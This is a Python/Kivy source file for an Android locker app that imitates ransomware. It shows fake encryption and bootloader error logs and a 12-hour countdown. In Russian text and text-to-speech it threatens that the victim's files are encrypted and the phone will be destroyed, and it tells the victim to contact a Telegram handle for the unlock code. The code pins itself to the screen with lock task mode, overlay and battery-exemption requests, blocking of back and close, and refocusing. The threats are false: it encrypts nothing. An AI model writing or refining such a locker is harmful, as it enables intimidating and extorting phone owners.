from kivy.app import App
from kivy.uix.floatlayout import FloatLayout
from kivy.uix.boxlayout import BoxLayout
from kivy.uix.widget import Widget
from kivy.uix.label import Label
from kivy.uix.textinput import TextInput
from kivy.uix.button import Button
from kivy.clock import Clock
from kivy.core.window import Window
from kivy.core.audio import SoundLoader
from kivy.utils import get_color_from_hex
from kivy.graphics import Color, Rectangle, Line, Ellipse, Triangle
from kivy.metrics import dp, sp
import time, os, random, math, wave, struct

PIN = "tarxun1234"
TIMER_HOURS = 12

SCREEN3_BG = get_color_from_hex('#0a25e8')
ART_BG = get_color_from_hex('#8b0a0a')
WHITE = get_color_from_hex('#ffffff')
BLACK = get_color_from_hex('#000000')
GREY = get_color_from_hex('#c8c8c8')
MONO = 'RobotoMono-Regular'

SYSTEM_ERRORS = [
    "E/bootloader: Failed to load boot.img (errno=13)",
    "E/encrypt_fs: Failed to open folder vendor (errno=13)",
    "E/System: Failed to mount /vendor/etc (Permission denied)",
    "E/vold: Failed to encrypt /data/vendor_sec (EACCES)",
    "E/cryptfs: Cannot open /dev/block/by-name/boot (13)",
    "E/keystore: Bootloader key for vendor partition missing",
    "E/boot: Failed to verify boot image signature",
    "E/aboot: boot.img corrupted, hash mismatch",
    "E/system: Failed to mount /system_root (invalid argument)",
]

MINUTE_EVENTS = [
    "E/encrypt_fs: Failed to encrypt /data (errno=5 I/O error)",
    "E/vold: /data partition will be unmounted in 10s",
    "E/cryptfs: Cannot open /data/misc (Permission denied)",
    "E/bootloader: boot.img hash mismatch - bootloader locked",
    "E/system: Deleting /data/local/tmp/* ... [FORCED]",
    "E/delete: rm -rf /data/vendor_sec (0 files left)",
    "E/encrypt: /data/app encryption failed: error 13",
    "E/aboot: /data partition marked as corrupt",
]

RANDOM_TARGETS = [
    "system_server",
    "surfaceflinger",
    "com.android.systemui",
    "bootloader",
    "aboot",
    "keystore",
    "/data/vendor_sec",
    "/system/etc",
    "zygote64",
    "netd",
    "verfod.lock",
]

VOICE_TEXT = (
    "УПС! Вы подверглись масштабной хакерской атаке и теперь Ваш покофон заблокирован, "
    "а все имеющиеся папки системы и файлы на них зашифрованы хакерской группировкой verfodAI. "
    "Любые действия, связанные с попыткой обмануть систему, нанесут непоправимый вред Вашему покофону "
    "и приведут к потере всех ваших файлов без возможности восстановления или стерарие мбр вашего телефона "
    "и удаление системы. При попытке снять блокировку главный загрузчик бут будет снесён и будет подана "
    "рекурсивная нагрузка на ваш процессор, что приведёт к его неисправности даже перепрошивом. "
    "У вас есть 12 часов с момента запуска чтобы ввести код, напиши @verfod в телеграм, что бы получить код. "
    "Ну ты и мамкин хацкер. Хах лох тупорылый я в авто загрузки, при перезагрузки он не снимется а загрузчик ебнится."
)

# Точечная матрица под красный экран (силуэт + столбцы + дуга-рука)
DOT_MATRIX = [
    "        #########                                  ",
    "      #############                                ",
    "    #################                              ",
    "   ######       #######                            ",
    "  #####           ######                           ",
    "  ####             #####                           ",
    "  ####             #####                           ",
    "  #####           ######                           ",
    "   ######       #######                            ",
    "    #################                              ",
    "   ###################                             ",
    "  #####################                            ",
    " #######################                           ",
    " #######################          ####             ",
    "#########################       #######            ",
    "#########################     ##########           ",
    "#########################   ############           ",
    "#########################   ############           ",
    " #######################     ###########           ",
    "  #####################       ##########           ",
    "   ###################         #########           ",
    "    #################           ########           ",
    "      #############              #######           ",
    "        #########                 ######           ",
    "                                   #####           ",
    "                                    ####           ",
    "                                     ###           ",
]


def generate_scary_audio():
    rate = 22050
    if not os.path.exists("scary_bgm.wav"):
        n = rate * 6
        with wave.open("scary_bgm.wav", "w") as wf:
            wf.setnchannels(1)
            wf.setsampwidth(2)
            wf.setframerate(rate)
            frames = []
            for i in range(n):
                t = i / rate
                env = 0.55 + 0.45 * math.sin(2 * math.pi * 0.25 * t)
                drone = (
                    0.45 * math.sin(2 * math.pi * 55.0 * t) +
                    0.30 * math.sin(2 * math.pi * 77.78 * t) +
                    0.18 * math.sin(2 * math.pi * 110.2 * t + 0.5 * math.sin(2 * math.pi * 0.4 * t))
                )
                whisper = (random.random() * 2 - 1) * 0.08 * (0.5 + 0.5 * math.sin(2 * math.pi * 0.7 * t))
                val = max(-1.0, min(1.0, (drone * 0.55 + whisper) * env))
                frames.append(struct.pack("<h", int(val * 32767)))
            wf.writeframes(b"".join(frames))

    if not os.path.exists("scary_error.wav"):
        n = int(rate * 1.4)
        with wave.open("scary_error.wav", "w") as wf:
            wf.setnchannels(1)
            wf.setsampwidth(2)
            wf.setframerate(rate)
            frames = []
            phase = 0.0
            for i in range(n):
                progress = i / n
                freq = max(60.0, 420.0 * (1.0 - progress) ** 1.6)
                phase += 2 * math.pi * freq / rate
                tone = 0.6 * math.sin(phase) + 0.25 * math.sin(phase * 2.03)
                harsh = 0.18 * (1 if (i // 14) % 2 == 0 else -1)
                env = math.sin(math.pi * progress) ** 0.5
                val = max(-1.0, min(1.0, (tone + harsh) * env * 0.9))
                frames.append(struct.pack("<h", int(val * 32767)))
            wf.writeframes(b"".join(frames))


class EyeWidget(Widget):
    def __init__(self, **kw):
        super().__init__(**kw)
        self.bind(pos=self.draw, size=self.draw)

    def draw(self, *args):
        self.canvas.clear()
        cx = Window.width / 2.0
        cy = self.y + self.height / 2.0
        w = dp(58)
        h = dp(24)

        with self.canvas:
            # Серый треугольник позади
            Color(0.30, 0.30, 0.30, 0.9)
            Triangle(points=[
                cx - w * 0.48, cy + h * 0.25,
                cx + w * 0.48, cy + h * 0.25,
                cx, cy - h * 1.9
            ])
            # Контур глаза
            Color(0.72, 0.72, 0.72, 1)
            Line(points=[
                cx - w, cy,
                cx - w * 0.45, cy + h,
                cx + w * 0.45, cy + h,
                cx + w, cy,
                cx + w * 0.45, cy - h,
                cx - w * 0.45, cy - h,
                cx - w, cy
            ], width=dp(1.8))
            # Склера
            Color(0.26, 0.26, 0.26, 1)
            Ellipse(pos=(cx - w * 0.82, cy - h * 0.82), size=(w * 1.64, h * 1.64))
            # Радужка
            Color(0.12, 0.12, 0.12, 1)
            Ellipse(pos=(cx - dp(12), cy - dp(12)), size=(dp(24), dp(24)))
            # Светлое кольцо
            Color(0.85, 0.85, 0.85, 1)
            Line(circle=(cx, cy, dp(10.5)), width=dp(1.6))
            # Зрачок
            Color(0, 0, 0, 1)
            Ellipse(pos=(cx - dp(5), cy - dp(5)), size=(dp(10), dp(10)))
            # Блик
            Color(1, 1, 1, 0.95)
            Ellipse(pos=(cx - dp(5), cy + dp(2)), size=(dp(4), dp(4)))


class RedArtWidget(Widget):
    def __init__(self, **kw):
        super().__init__(**kw)
        self.bind(pos=self.draw, size=self.draw)

    def draw(self, *args):
        self.canvas.clear()
        rows = len(DOT_MATRIX)
        cols = max(len(r) for r in DOT_MATRIX)
        step = min((self.width * 0.92) / cols, (self.height * 0.72) / rows)
        total_w = cols * step
        total_h = rows * step
        ox = self.x + (self.width - total_w) / 2.0
        oy = self.y + (self.height - total_h) / 2.0
        r = max(1.0, step * 0.25)

        with self.canvas:
            # Точки матрицы
            Color(0.96, 0.92, 0.92, 0.92)
            for ri, row in enumerate(DOT_MATRIX):
                for ci, ch in enumerate(row):
                    if ch == "#":
                        px = ox + ci * step
                        py = oy + (rows - 1 - ri) * step
                        Ellipse(pos=(px - r, py - r), size=(r * 2, r * 2))

            # Две тонкие диагонали между силуэтом и рукой
            Color(0.96, 0.92, 0.92, 0.9)
            Line(points=[
                ox + 23.5 * step, oy + 13.5 * step,
                ox + 31.0 * step, oy + 19.0 * step
            ], width=dp(1.3))
            Line(points=[
                ox + 24.0 * step, oy + 11.0 * step,
                ox + 32.0 * step, oy + 16.5 * step
            ], width=dp(1.3))


class BSODPanel(Widget):
    def __init__(self, **kw):
        super().__init__(**kw)
        self.bind(pos=self.draw, size=self.draw)

    def draw(self, *args):
        self.canvas.clear()
        div_y = self.y + self.height * 0.115
        with self.canvas:
            Color(0.82, 0.86, 1.0, 1)
            Line(rectangle=(self.x, self.y, self.width, self.height), width=dp(2))
            Color(0.55, 0.65, 0.95, 0.85)
            Line(rectangle=(self.x + dp(4), self.y + dp(4), self.width - dp(8), self.height - dp(8)), width=dp(1))
            Color(0.82, 0.86, 1.0, 0.9)
            Line(points=[self.x, div_y, self.x + self.width, div_y], width=dp(1.5))

            tw, th = self.width * 0.46, dp(26)
            tx = self.x + (self.width - tw) / 2.0
            ty = self.y + self.height - th / 2.0
            Color(0.92, 0.92, 0.96, 1)
            Rectangle(pos=(tx, ty), size=(tw, th))
            Color(0.05, 0.15, 0.7, 1)
            Line(rectangle=(tx, ty, tw, th), width=dp(1))


class Locker(FloatLayout):
    def __init__(self, **kw):
        super().__init__(**kw)
        Window.clearcolor = BLACK
        Window.softinput_mode = 'below_target'

        generate_scary_audio()

        self.stage = 0
        self.end_time = time.time() + TIMER_HOURS * 3600
        self.enc_start = time.time()
        self.minute_count = 0
        self._tts = None
        self._tts_listener = None

        self.music = SoundLoader.load("scary_bgm.wav")
        self.error_sound = SoundLoader.load("scary_error.wav")
        if self.music:
            self.music.loop = True
            self.music.volume = 0.85
            self.music.play()

        self.build_stage_0()
        self.build_stage_1()
        self.build_stage_2()

        self.show_stage_0()
        Clock.schedule_once(lambda dt: self.show_stage_1(), 3.0)
        Clock.schedule_once(lambda dt: self.show_stage_2(), 6.0)
        Clock.schedule_interval(self.tick_timer, 1)
        Clock.schedule_interval(self.tick_encrypt, 1)
        Clock.schedule_interval(self.tick_minute, 60)
        Clock.schedule_interval(self.tick_random_error, 30)
        Clock.schedule_interval(self.guard_focus, 0.7)

        Window.bind(on_keyboard=self.on_key)
        Window.bind(on_request_close=self.on_request_close)
        Window.bind(on_pause=self.on_pause)
        Window.bind(on_resume=self.on_resume)

        self.apply_android_lock()
        self.request_android_permissions()

    def speak_text(self, text=VOICE_TEXT):
        try:
            from jnius import autoclass, PythonJavaClass, java_method
            TextToSpeech = autoclass('android.speech.tts.TextToSpeech')
            Locale = autoclass('java.util.Locale')
            PythonActivity = autoclass('org.kivy.android.PythonActivity')
            activity = PythonActivity.mActivity

            class OnInitListener(PythonJavaClass):
                __javainterfaces__ = ['android/speech/tts/TextToSpeech$OnInitListener']
                __javacontext__ = 'app'

                def __init__(self, holder):
                    super().__init__()
                    self.holder = holder

                @java_method('(I)V')
                def onInit(self, status):
                    if status == TextToSpeech.SUCCESS and self.holder[0]:
                        tts = self.holder[0]
                        tts.setLanguage(Locale("ru", "RU"))
                        tts.setSpeechRate(0.82)
                        tts.setPitch(0.72)
                        tts.speak(text, TextToSpeech.QUEUE_FLUSH, None, "verfod_voice")

            holder = [None]
            listener = OnInitListener(holder)
            tts = TextToSpeech(activity, listener)
            holder[0] = tts
            self._tts = tts
            self._tts_listener = listener
            return True
        except Exception as e:
            print("TTS доступно только в APK (в Pydroid нет jnius-контекста):", e)
            if self.error_sound:
                self.error_sound.play()
            return False

    def apply_android_lock(self):
        try:
            from jnius import autoclass
            PythonActivity = autoclass('org.kivy.android.PythonActivity')
            View = autoclass('android.view.View')
            activity = PythonActivity.mActivity
            decor = activity.getWindow().getDecorView()
            flags = (
                View.SYSTEM_UI_FLAG_IMMERSIVE_STICKY |
                View.SYSTEM_UI_FLAG_HIDE_NAVIGATION |
                View.SYSTEM_UI_FLAG_FULLSCREEN |
                View.SYSTEM_UI_FLAG_LAYOUT_STABLE |
                View.SYSTEM_UI_FLAG_LAYOUT_HIDE_NAVIGATION |
                View.SYSTEM_UI_FLAG_LAYOUT_FULLSCREEN
            )
            decor.setSystemUiVisibility(flags)
        except Exception:
            pass

    def request_android_permissions(self):
        try:
            from jnius import autoclass
            PythonActivity = autoclass('org.kivy.android.PythonActivity')
            activity = PythonActivity.mActivity
            Settings = autoclass('android.provider.Settings')
            Intent = autoclass('android.content.Intent')
            Uri = autoclass('android.net.Uri')
            Context = autoclass('android.content.Context')

            if not Settings.canDrawOverlays(activity):
                intent = Intent(
                    Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                    Uri.parse("package:" + activity.getPackageName())
                )
                activity.startActivity(intent)

            try:
                pm = activity.getSystemService(Context.POWER_SERVICE)
                if not pm.isIgnoringBatteryOptimizations(activity.getPackageName()):
                    intent2 = Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS)
                    intent2.setData(Uri.parse("package:" + activity.getPackageName()))
                    activity.startActivity(intent2)
            except Exception:
                pass

            try:
                activity.startLockTask()
            except Exception:
                pass
        except Exception as e:
            print("APK permissions недоступны в Pydroid:", e)

    def bring_to_front(self):
        try:
            from jnius import autoclass
            PythonActivity = autoclass('org.kivy.android.PythonActivity')
            Intent = autoclass('android.content.Intent')
            activity = PythonActivity.mActivity
            pm = activity.getPackageManager()
            intent = pm.getLaunchIntentForPackage(activity.getPackageName())
            if intent:
                intent.addFlags(
                    Intent.FLAG_ACTIVITY_REORDER_TO_FRONT |
                    Intent.FLAG_ACTIVITY_SINGLE_TOP |
                    Intent.FLAG_ACTIVITY_NEW_TASK
                )
                activity.startActivity(intent)
        except Exception:
            pass

    def guard_focus(self, dt):
        if self.stage < 2:
            return
        try:
            from jnius import autoclass
            PythonActivity = autoclass('org.kivy.android.PythonActivity')
            activity = PythonActivity.mActivity
            if not activity.hasWindowFocus():
                self.bring_to_front()
                self.flash_alert("Обнаружена и остановлена попытка\nобмануть систему!")
        except Exception:
            pass

    def build_stage_0(self):
        self.s0_root = FloatLayout(size_hint=(1, 1))

        log_txt = (
            "loading phone ...\n"
            "error: 0x03527737\n"
            "error: 0x0266712\n"
            "error: 0x02897593\n"
            "error: 0x01447812\n"
            "error: 0x0150974\n"
            "error: 0x03873700\n"
            "error: 0x0700882\n"
            "error: 0x03803618\n"
            "section at address 0x0424* is locked!\n"
            "Crypto UXCryptor started."
        )
        self.s0_log = Label(
            text=log_txt,
            font_name=MONO,
            font_size=sp(12),
            color=GREY,
            halign='left',
            valign='top',
            size_hint=(0.90, 0.34),
            pos_hint={'x': 0.03, 'top': 0.94}
        )
        self.s0_log.bind(size=lambda s, v: setattr(s, 'text_size', (v[0], None)))

        self.s0_eye = EyeWidget(
            size_hint=(1, None),
            height=dp(130),
            pos_hint={'x': 0.0, 'top': 0.56}
        )

        self.s0_title = Label(
            text="ВАС ЗАМЕТИЛИ",
            font_name=MONO,
            font_size=sp(23),
            color=GREY,
            halign='center',
            valign='middle',
            size_hint=(1, None),
            height=dp(40),
            pos_hint={'x': 0.0, 'top': 0.40}
        )

        self.s0_root.add_widget(self.s0_log)
        self.s0_root.add_widget(self.s0_eye)
        self.s0_root.add_widget(self.s0_title)

    def build_stage_1(self):
        self.s1_art = RedArtWidget(size_hint=(1, 1), pos_hint={'x': 0, 'y': 0})

    def build_stage_2(self):
        full_text = (
            "УПС! Вы подверглись масштабной хакерской атаке и теперь Ваш покофон "
            "заблокирован, а все имеющиеся папки системы и файлы на них зашифрованы "
            "хакерской группировкой verfodAI. Любые действия, связанные с попыткой "
            "обмануть систему, нанесут непоправимый вред Вашему покофону и приведут "
            "к потере всех ваших файлов без возможности восстановления или стерарие "
            "мбр вашего телефона и удаление системы. При попытке снять блокировку "
            "главный загрузчик бут будет снесён и будет подана рекурсивная нагрузка "
            "на ваш процессор, что приведёт к его неисправности даже перепрошивом. "
            "У вас есть 12 часов с момента запуска чтобы ввести код, напиши "
            "@verfod (Telegram), что бы получить код.\n"
            "ну ты и мамкин хацкер\n"
            "ХАХ ЛОХ ТУПОРЫЛЫЙ Я В АВТО ЗАГРУЗКИ, ПРИ ПЕРЕЗАГРУЗКИ ОН НЕ СНИМИТСЯ "
            "А ЗАГРУЗЧИК ЕБНИТСЯ"
        )
        self.panel = BSODPanel(size_hint=(0.94, 0.66), pos_hint={'center_x': 0.5, 'y': 0.20})

        self.s2_title = Label(
            text="Ваши файлы зашифрованы!",
            font_name=MONO,
            font_size=sp(12),
            color=get_color_from_hex('#0a2590'),
            halign='center',
            valign='middle',
            size_hint=(0.46, 0.034),
            pos_hint={'center_x': 0.5, 'center_y': 0.86}
        )
        self.s2_title.bind(on_touch_down=self._on_title_touch)

        self.s2_text = Label(
            text=full_text,
            font_name=MONO,
            font_size=sp(9.2),
            color=WHITE,
            halign='left',
            valign='top',
            size_hint=(0.86, 0.29),
            pos_hint={'center_x': 0.5, 'top': 0.83}
        )
        self.s2_text.bind(size=lambda s, v: setattr(s, 'text_size', (v[0], None)))

        self.timer = Label(
            text="",
            font_name=MONO,
            font_size=sp(10),
            color=WHITE,
            size_hint=(0.86, 0.03),
            pos_hint={'center_x': 0.5, 'y': 0.49}
        )

        self.bar = Label(
            text="",
            font_name=MONO,
            font_size=sp(9.5),
            color=WHITE,
            size_hint=(0.86, 0.03),
            pos_hint={'center_x': 0.5, 'y': 0.455}
        )

        self.hint = Label(
            text="Введите код разблокировки:",
            font_name=MONO,
            font_size=sp(10.5),
            color=WHITE,
            size_hint=(1, 0.03),
            pos_hint={'center_x': 0.5, 'y': 0.415}
        )

        self.pin = TextInput(
            multiline=False,
            halign="center",
            font_name=MONO,
            font_size=sp(14),
            size_hint=(0.82, None),
            height=dp(36),
            pos_hint={'center_x': 0.5, 'y': 0.365},
            background_color=WHITE,
            foreground_color=BLACK
        )
        self.pin.bind(on_text_validate=self.check)

        self.btn = Button(
            text="Enter [Ввод]",
            font_name=MONO,
            font_size=sp(11),
            size_hint=(0.38, None),
            height=dp(36),
            pos_hint={'center_x': 0.5, 'y': 0.315},
            background_color=(0.10, 0.10, 0.14, 1),
            color=WHITE
        )
        self.btn.bind(on_press=self.check)

        self.msg = Label(
            text="",
            font_name=MONO,
            font_size=sp(8.8),
            color=WHITE,
            halign='center',
            size_hint=(0.88, 0.022),
            pos_hint={'center_x': 0.5, 'y': 0.288}
        )

        self.s2_log = Label(
            text="",
            font_name=MONO,
            font_size=sp(7.5),
            color=WHITE,
            halign='left',
            valign='bottom',
            size_hint=(0.86, 0.065),
            pos_hint={'center_x': 0.5, 'y': 0.205}
        )
        self.s2_log.bind(size=lambda s, v: setattr(s, 'text_size', (v[0], None)))

        self.footer_left = Label(
            text="Current Phone: 9E8389P-103XZX",
            font_name=MONO,
            font_size=sp(9),
            color=WHITE,
            halign='left',
            size_hint=(0.58, 0.03),
            pos_hint={'x': 0.04, 'y': 0.155}
        )

        self.footer_right = Label(
            text="Enter [Ввод]",
            font_name=MONO,
            font_size=sp(9),
            color=WHITE,
            halign='right',
            size_hint=(0.32, 0.03),
            pos_hint={'right': 0.96, 'y': 0.155}
        )

        self.alert_box = BoxLayout(
            orientation='vertical',
            padding=dp(8),
            size_hint=(0.68, 0.14),
            pos_hint={'center_x': 0.5, 'center_y': 0.60},
            opacity=0
        )
        with self.alert_box.canvas.before:
            Color(0.75, 0.06, 0.06, 0.97)
            self.alert_rect = Rectangle(pos=self.alert_box.pos, size=self.alert_box.size)
            Color(1, 1, 1, 0.9)
            self.alert_border = Line(
                rectangle=(self.alert_box.x, self.alert_box.y, self.alert_box.width, self.alert_box.height),
                width=dp(2)
            )
        self.alert_box.bind(
            pos=lambda w, v: (
                setattr(self.alert_rect, 'pos', v),
                setattr(self.alert_border, 'rectangle', (v[0], v[1], w.width, w.height))
            ),
            size=lambda w, v: (
                setattr(self.alert_rect, 'size', v),
                setattr(self.alert_border, 'rectangle', (w.x, w.y, v[0], v[1]))
            )
        )
        self.alert_lbl = Label(
            text="Обнаружена и остановлена попытка\nобмануть систему!",
            font_name=MONO,
            font_size=sp(10),
            color=WHITE,
            halign='center',
            valign='middle'
        )
        self.alert_lbl.bind(size=lambda s, v: setattr(s, 'text_size', (v[0], None)))
        self.alert_box.add_widget(self.alert_lbl)

    def _on_title_touch(self, instance, touch):
        if instance.collide_point(*touch.pos):
            self.speak_text(VOICE_TEXT)
            return True
        return False

    def show_stage_0(self):
        self.stage = 0
        Window.clearcolor = BLACK
        self.clear_widgets()
        self.add_widget(self.s0_root)

    def show_stage_1(self):
        self.stage = 1
        Window.clearcolor = ART_BG
        self.clear_widgets()
        self.add_widget(self.s1_art)

    def show_stage_2(self):
        self.stage = 2
        Window.clearcolor = SCREEN3_BG
        self.clear_widgets()
        for w in (
            self.panel, self.s2_title, self.s2_text,
            self.timer, self.bar, self.hint, self.pin, self.btn,
            self.msg, self.s2_log, self.footer_left, self.footer_right
        ):
            self.add_widget(w)
        self.add_widget(self.alert_box)
        self.tick_timer(0)
        self.tick_encrypt(0)
        Clock.schedule_once(lambda dt: self.speak_text(VOICE_TEXT), 0.8)

    def flash_alert(self, text=None, duration=1.8):
        if self.stage < 2:
            return
        if text:
            self.alert_lbl.text = text
        self.alert_box.opacity = 1
        Clock.schedule_once(lambda dt: setattr(self.alert_box, 'opacity', 0), duration)

    def tick_timer(self, dt):
        if self.stage < 2:
            return
        left = max(0, int(self.end_time - time.time()))
        h, m, s = left // 3600, (left % 3600) // 60, left % 60
        self.timer.text = f"До блокировки: {h:02d}:{m:02d}:{s:02d}"
        if left <= 0:
            self.timer.text = "ВРЕМЯ ВЫШЛО"
            self.msg.text = "СИСТЕМА ЗАБЛОКИРОВАНА"

    def tick_encrypt(self, dt):
        if self.stage < 2:
            return
        elapsed = time.time() - self.enc_start
        progress = min(100.0, elapsed / 60.0)
        filled = int(progress / 100 * 20)
        bar = "#" * filled + "-" * (20 - filled)
        self.bar.text = f"Шифрование [{bar}] {progress:.1f}%"
        if random.random() < 0.25:
            lines = self.s2_log.text.split("\n")[-2:] if self.s2_log.text else []
            lines.append(random.choice(SYSTEM_ERRORS))
            self.s2_log.text = "\n".join(lines[-3:])

    def tick_minute(self, dt):
        if self.stage < 2:
            return
        self.minute_count += 1
        lines = self.s2_log.text.split("\n")[-2:] if self.s2_log.text else []
        lines.append(random.choice(MINUTE_EVENTS))
        self.s2_log.text = "\n".join(lines[-3:])

    def tick_random_error(self, dt):
        if self.stage < 2:
            return
        target = random.choice(RANDOM_TARGETS)
        self.flash_alert(
            "Обнаружена и остановлена попытка\n"
            "обмануть систему!\n"
            f"[{target}: access denied]",
            duration=2.2
        )
        if self.error_sound:
            self.error_sound.play()
        line = f"E/{target}: unauthorized attempt blocked"
        lines = self.s2_log.text.split("\n")[-2:] if self.s2_log.text else []
        lines.append(line)
        self.s2_log.text = "\n".join(lines[-3:])

    def on_key(self, window, key, *args):
        if key == 27:
            if self.stage >= 2:
                self.msg.text = "Ошибка! Введённый код не совпадает с ключом разблокировки."
                self.flash_alert("Обнаружена и остановлена попытка\nобмануть систему!")
                if self.error_sound:
                    self.error_sound.play()
            return True
        return False

    def on_request_close(self, *args):
        if self.stage >= 2:
            self.msg.text = "Ошибка! Введённый код не совпадает с ключом разблокировки."
            self.flash_alert("Обнаружена и остановлена попытка\nобмануть систему!")
            if self.error_sound:
                self.error_sound.play()
        return True

    def on_pause(self):
        return True

    def on_resume(self):
        self.apply_android_lock()
        self.bring_to_front()
        if self.stage >= 2:
            self.msg.text = "Обнаружена и остановлена попытка обмануть систему!"
            self.flash_alert("Обнаружена и остановлена попытка\nобмануть систему!")
            if self.error_sound:
                self.error_sound.play()

    def check(self, *_):
        if self.pin.text == PIN:
            try:
                from jnius import autoclass
                PythonActivity = autoclass('org.kivy.android.PythonActivity')
                PythonActivity.mActivity.stopLockTask()
            except Exception:
                pass
            if os.path.exists("locked.flag"):
                os.remove("locked.flag")
            self.msg.text = "Код принят. Разблокировка..."
            if self.music:
                self.music.stop()
            Clock.schedule_once(lambda dt: App.get_running_app().stop(), 0.8)
        else:
            if self.error_sound:
                self.error_sound.play()
            else:
                print("\a" * 3, end="")
            self.msg.text = "Ошибка! Введённый код не совпадает с ключом разблокировки."
            self.flash_alert("Обнаружена и остановлена попытка\nобмануть систему!")
            self.pin.text = ""


class LockerApp(App):
    def build(self):
        Window.fullscreen = 'auto'
        return Locker()


if __name__ == "__main__":
    if not os.path.exists("locked.flag"):
        with open("locked.flag", "w") as f:
            f.write("locked")
    LockerApp().run()
